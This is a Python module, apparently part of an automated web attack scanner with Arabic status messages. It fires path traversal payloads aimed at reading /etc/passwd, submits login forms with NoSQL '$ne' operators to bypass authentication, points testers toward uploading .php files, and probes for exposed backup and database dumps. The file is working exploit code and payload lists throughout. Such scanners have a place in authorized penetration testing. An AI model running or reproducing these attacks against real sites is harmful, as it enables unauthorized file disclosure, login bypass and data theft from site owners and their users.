# -*- coding: utf-8 -*-
import core as K
import re, urllib.parse

LFI = ["../../../../etc/passwd","....//....//....//etc/passwd","/etc/passwd",
       "../../../../etc/hosts","..%2f..%2f..%2fetc%2fpasswd","/etc/hostname"]
SIG = ["root:x:0:0","daemon:x:1:1","bin:x:2:2"]

def _lfi():
    K.head("قراءة ملفات (LFI)")
    K.typeln("trying path traversal payloads ...")
    n = 0; done = set()
    for k, vals in K.PARAMS.items():
        for full, v in vals[:2]:
            if (urllib.parse.urlsplit(full).path, k) in done: break
            sp = urllib.parse.urlsplit(full)
            for pl in LFI:
                qs = urllib.parse.parse_qs(sp.query); qs[k] = [pl]
                u = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
                c, h, b, _ = K.fetch(u)
                if c is None: continue
                t = K.txt(b)
                for s in SIG:
                    if s in t:
                        K.say("  ✔ قريت ملف عبر %s [%s]" % (sp.path, k))
                        K.hit("قراءة ملفات (LFI) في %s (خانة %s)" % (sp.path, k), "high", u,
                              "الـ payload رجع " + s, "lfi")
                        done.add((sp.path, k)); n += 1
                        break
                if n >= 3: return n
    if not n: K.miss("مفيش قراءة ملفات")
    return n

def _nosql(forms):
    K.head("NoSQL Injection")
    K.typeln("trying nosql operators ...")
    n = 0
    for f in forms:
        names = [x for x, t, v in f["fields"]]
        if len(names) < 2: continue
        if re.search(r"register|signup|create", f["action_full"], re.I): continue
        c0, h0, b0, _ = K.submit(f, {})
        base = K.txt(b0)
        payload = {names[0] + "[$ne]": "x", names[1] + "[$ne]": "x"}
        c, h, b, _ = K.submit(f, payload)
        if c is None: continue
        t = K.txt(b)
        if re.search(r"logout|dashboard|welcome", t, re.I) and not re.search(r"logout|dashboard|welcome", base, re.I):
            K.say("  ✔ نجح في " + f["action_full"])
            K.hit("NoSQL Injection في " + f["action_full"], "high", f["action_full"],
                  "الـ $ne عدّى تسجيل الدخول", "nosql")
            n += 1
    if not n: K.miss("مفيش NoSQL")

def _upload(forms):
    K.head("رفع الملفات")
    K.typeln("looking for file upload forms ...")
    n = 0
    for f in forms:
        if any(t == "file" for x, t, v in f["fields"]):
            K.say("  " + f["action_full"])
            K.hit("فورم رفع ملفات محتاج تجربة بإيدك", "medium", f["action_full"],
                  "جرب ترفع .php أو .phtml", "upload")
            n += 1
    if not n: K.miss("مفيش فورم رفع")

def _backup():
    K.head("ملفات النسخ الاحتياطي")
    K.typeln("looking for backup files ...")
    n = 0
    for page in ("index","app","config","portal","db","backup"):
        for ext in (".bak",".old","~",".swp",".sql",".zip",".txt"):
            u = K.BASE + "/" + page + ext
            c, h, b, _ = K.fetch(u)
            if c == 200 and len(b) > 20:
                K.say("  ✔ " + u)
                K.hit("ملف مكشوف: /%s%s" % (page, ext), "high", u, "%d بايت" % len(b), "paths")
                n += 1
    if not n: K.miss("مفيش نسخ احتياطي مكشوف")

def run():
    forms = K.FORMS or (K.crawl() and K.FORMS)
    _lfi(); _nosql(forms); _upload(forms); _backup()
